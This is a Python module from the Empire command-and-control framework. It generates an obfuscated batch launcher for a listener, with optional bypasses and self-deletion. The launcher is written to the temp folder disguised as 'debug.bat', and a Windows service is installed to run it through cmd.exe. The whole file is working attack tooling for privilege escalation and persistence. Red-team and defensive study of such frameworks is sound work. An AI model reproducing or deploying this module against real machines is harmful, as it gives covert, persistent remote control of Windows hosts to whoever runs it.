from empire.server.core.exceptions import ModuleValidationException
from empire.server.core.module_context import ModuleContext
from empire.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        service_name = params["ServiceName"]

        # # get just the code needed for the specified function
        # script = helpers.generate_dynamic_powershell_script(moduleCode, "Write-ServiceEXECMD")

        # generate the .bat launcher code to write out to the specified location
        launcher = context.main_menu.stagertemplatesv2.new_instance(
            "windows_launcher_bat"
        )
        launcher.options["Listener"]["Value"] = params["Listener"]
        launcher.options["ObfuscateCommand"]["Value"] = params["ObfuscateCommand"]
        launcher.options["Obfuscate"]["Value"] = params["Obfuscate"]
        launcher.options["Bypasses"]["Value"] = params["Bypasses"]
        launcher.options["Delete"]["Value"] = params["Delete"]

        launcher_code = launcher.generate()

        # PowerShell code to write the launcher.bat out
        script_end = ';$tempLoc = "$env:temp\\debug.bat"'
        script_end += '\n$batCode = @"\n' + launcher_code + '"@\n'
        script_end += "$batCode | Out-File -Encoding ASCII $tempLoc ;\n"
        script_end += '"Launcher bat written to $tempLoc `n";\n'

        if launcher_code == "":
            raise ModuleValidationException("Error in launcher .bat generation.")

        script_end += (
            '\nInstall-ServiceBinary -ServiceName "'
            + str(service_name)
            + '" -Command "C:\\Windows\\System32\\cmd.exe /C $tempLoc"'
        )

        return context.finish(script_end)
